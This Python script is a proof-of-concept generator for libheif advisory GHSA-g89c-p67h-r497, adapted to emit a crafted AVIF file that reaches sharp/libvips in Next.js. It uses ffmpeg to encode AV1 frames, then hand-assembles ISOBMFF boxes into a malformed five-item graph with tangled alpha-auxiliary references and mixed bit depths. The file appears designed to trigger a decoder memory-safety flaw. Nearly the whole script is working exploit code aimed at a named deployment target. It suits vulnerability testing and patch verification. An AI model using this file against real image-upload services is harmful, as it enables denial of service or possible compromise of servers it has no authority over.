#!/usr/bin/env python3
"""
AVIF (av01) variant of the libheif GHSA-g89c-p67h-r497 PoC generator.

The vendor advisory (strukturag/libheif GHSA-g89c-p67h-r497) publishes a
generator that builds a HEIC file with hvc1 items.  sharp's prebuilt libvips
is compiled without an HEVC decoder (only .avif is registered by libheif), so
for Next.js / sharp the same item graph has to be expressed with AV1 (av01)
items inside an AVIF-branded file.

This script produces exactly the same five-item graph as the vendor PoC:

  item 1  av01  64x64 8-bit   color image, alpha aux -> item 2
  item 2  av01  64x64 8-bit   alpha aux of item 1
  item 3  iden  64x64 (ispe)  derived from item 1; alpha aux of item 5;
                              own alpha -> item 4
  item 4  av01  64x64 10-bit  alpha aux of item 3
  item 5  av01  128x128 8-bit primary item, alpha -> item 3

Prerequisites: Python 3.6+, ffmpeg with libaom-av1.

Usage: python3 gen_avif_poc.py [out.avif]
"""

import io
import os
import struct
import subprocess
import sys
import tempfile


def _generate_avif(width, height, pix_fmt):
    """Encode one grey frame as a single-item AVIF with ffmpeg and return
    (av1C box bytes, item data bytes)."""
    fd, path = tempfile.mkstemp(suffix=".avif")
    os.close(fd)
    try:
        subprocess.run([
            "ffmpeg", "-y", "-f", "lavfi",
            "-i", f"color=c=gray:s={width}x{height}",
            "-frames:v", "1", "-c:v", "libaom-av1",
            "-still-picture", "1",
            "-pix_fmt", pix_fmt, "-f", "avif", path,
        ], capture_output=True, check=True)
        with open(path, "rb") as f:
            data = f.read()
    finally:
        os.unlink(path)
    return _extract_avif_parts(data)


def _iter_boxes(data, start=0, end=None):
    if end is None:
        end = len(data)
    i = start
    while i + 8 <= end:
        size = struct.unpack(">I", data[i:i + 4])[0]
        typ = data[i + 4:i + 8]
        hdr = 8
        if size == 1:
            size = struct.unpack(">Q", data[i + 8:i + 16])[0]
            hdr = 16
        elif size == 0:
            size = end - i
        if size < hdr or i + size > end:
            break
        yield typ, i, size, hdr
        i += size


def _find_box(data, typ, start=0, end=None):
    for t, i, size, hdr in _iter_boxes(data, start, end):
        if t == typ:
            return data[i:i + size], i, size, hdr
    return None, None, None, None


def _parse_iloc(payload):
    ver = payload[0]
    off = 4
    b = payload[off]; off += 1
    offset_size = b >> 4
    length_size = b & 0x0F
    b = payload[off]; off += 1
    base_offset_size = b >> 4
    index_size = (b & 0x0F) if ver in (1, 2) else 0
    item_count = struct.unpack(">H", payload[off:off + 2])[0]
    off += 2
    items = {}
    for _ in range(item_count):
        item_id = struct.unpack(">H", payload[off:off + 2])[0]
        off += 2
        if ver in (1, 2):
            off += 2  # construction_method
        off += 2  # data_reference_index
        base = int.from_bytes(payload[off:off + base_offset_size], "big")
        off += base_offset_size
        extent_count = struct.unpack(">H", payload[off:off + 2])[0]
        off += 2
        extents = []
        for _ in range(extent_count):
            if index_size:
                off += index_size
            eo = int.from_bytes(payload[off:off + offset_size], "big")
            off += offset_size
            el = int.from_bytes(payload[off:off + length_size], "big")
            off += length_size
            extents.append((base + eo, el))
        items[item_id] = extents
    return items


def _extract_avif_parts(data):
    meta, mi, msize, mhdr = _find_box(data, b"meta")
    if meta is None:
        raise RuntimeError("no meta box in ffmpeg AVIF output")
    meta_payload = meta[mhdr + 4:]  # skip FullBox version/flags

    pitm, _, _, _ = _find_box(meta_payload, b"pitm")
    if pitm is None:
        raise RuntimeError("no pitm box")
    pitm_payload = pitm[8:]
    if pitm_payload[0] == 0:
        primary_id = struct.unpack(">H", pitm_payload[4:6])[0]
    else:
        primary_id = struct.unpack(">I", pitm_payload[4:8])[0]

    iloc, _, _, _ = _find_box(meta_payload, b"iloc")
    if iloc is None:
        raise RuntimeError("no iloc box")
    extents = _parse_iloc(iloc[8:])[primary_id]
    item_data = b"".join(data[o:o + l] for o, l in extents)

    iprp, _, _, _ = _find_box(meta_payload, b"iprp")
    ipco, _, _, _ = _find_box(iprp[8:], b"ipco")
    av1c, _, _, _ = _find_box(ipco[8:], b"av1C")
    if av1c is None:
        raise RuntimeError("no av1C box")
    return av1c, item_data


def _box(tag, p=b""):
    return struct.pack(">I", 8 + len(p)) + tag + p


def _fullbox(tag, ver, flags, p=b""):
    return _box(tag, struct.pack(">I", (ver << 24) | flags) + p)


def build_poc(out_w=128, out_h=128, alpha_size=64):
    print(f"[*] Generating AVIF bitstreams (alpha {alpha_size}x{alpha_size}, output {out_w}x{out_h}) ...")
    av1c_8_a, d1 = _generate_avif(alpha_size, alpha_size, "yuv420p")
    av1c_10_a, d4 = _generate_avif(alpha_size, alpha_size, "yuv420p10le")
    av1c_8_o, d5 = _generate_avif(out_w, out_h, "yuv420p")
    d2 = d1

    ftyp = _box(b"ftyp", b"avif" + struct.pack(">I", 0) + b"avif" + b"mif1")
    mdat = _box(b"mdat", d1 + d2 + d4 + d5)
    base = len(ftyp) + 8
    o1 = base
    o2 = o1 + len(d1)
    o4 = o2 + len(d2)
    o5 = o4 + len(d4)

    hdlr = _fullbox(b"hdlr", 0, 0,
                    struct.pack(">I", 0) + b"pict" + b"\x00" * 12 + b"\x00")
    pitm = _fullbox(b"pitm", 0, 0, struct.pack(">H", 5))

    def infe(iid, typ, nm=b""):
        return _fullbox(b"infe", 2, 0,
                        struct.pack(">HH", iid, 0) + typ + nm + b"\x00")

    iinf = _fullbox(b"iinf", 0, 0, struct.pack(">H", 5) +
                    infe(1, b"av01") + infe(2, b"av01") + infe(3, b"iden") +
                    infe(4, b"av01") + infe(5, b"av01"))

    def sref(rt, fi, tl):
        return _box(rt, struct.pack(">HH", fi, len(tl)) +
                    b"".join(struct.pack(">H", t) for t in tl))

    iref = _fullbox(b"iref", 0, 0,
                    sref(b"auxl", 2, [1]) + sref(b"dimg", 3, [1]) +
                    sref(b"auxl", 3, [5]) + sref(b"auxl", 4, [3]))

    ispe_a = _fullbox(b"ispe", 0, 0, struct.pack(">II", alpha_size, alpha_size))
    ispe_o = _fullbox(b"ispe", 0, 0, struct.pack(">II", out_w, out_h))
    auxc = _fullbox(b"auxC", 0, 0,
                    b"urn:mpeg:mpegB:cicp:systems:auxiliary:alpha\x00")
    # property indices: 1=ispe_a, 2=ispe_o, 3=av1C 8-bit alpha, 4=av1C 10-bit,
    #                   5=av1C 8-bit output, 6=auxC
    ipco = _box(b"ipco", ispe_a + ispe_o + av1c_8_a + av1c_10_a + av1c_8_o + auxc)

    def ipma_e(iid, al):
        return struct.pack(">HB", iid, len(al)) + \
            b"".join(struct.pack("B", ((1 if e else 0) << 7) | (i & 0x7F))
                     for e, i in al)

    ipma = _fullbox(b"ipma", 0, 0, struct.pack(">I", 5) +
                    ipma_e(1, [(1, 1), (1, 3)]) +
                    ipma_e(2, [(1, 1), (1, 3), (1, 6)]) +
                    ipma_e(3, [(1, 1), (1, 6)]) +
                    ipma_e(4, [(1, 1), (1, 4), (1, 6)]) +
                    ipma_e(5, [(1, 2), (1, 5)]))
    iprp = _box(b"iprp", ipco + ipma)

    def iloc_i(iid, off, ln):
        return struct.pack(">HHHII", iid, 0, 1, off, ln)

    def iloc_e(iid):
        return struct.pack(">HHH", iid, 0, 0)

    iloc = _fullbox(b"iloc", 0, 0,
                    struct.pack("BB", 0x44, 0x00) + struct.pack(">H", 5) +
                    iloc_i(1, o1, len(d1)) + iloc_i(2, o2, len(d2)) +
                    iloc_e(3) + iloc_i(4, o4, len(d4)) + iloc_i(5, o5, len(d5)))

    meta = _fullbox(b"meta", 0, 0, hdlr + pitm + iinf + iref + iprp + iloc)
    return ftyp + mdat + meta


if __name__ == "__main__":
    out = sys.argv[1] if len(sys.argv) > 1 else "poc.avif"
    out_w = int(sys.argv[2]) if len(sys.argv) > 2 else 128
    out_h = int(sys.argv[3]) if len(sys.argv) > 3 else 128
    alpha_size = int(sys.argv[4]) if len(sys.argv) > 4 else 64
    with open(out, "wb") as f:
        f.write(build_poc(out_w, out_h, alpha_size))
    print(f"[+] Written {out}")
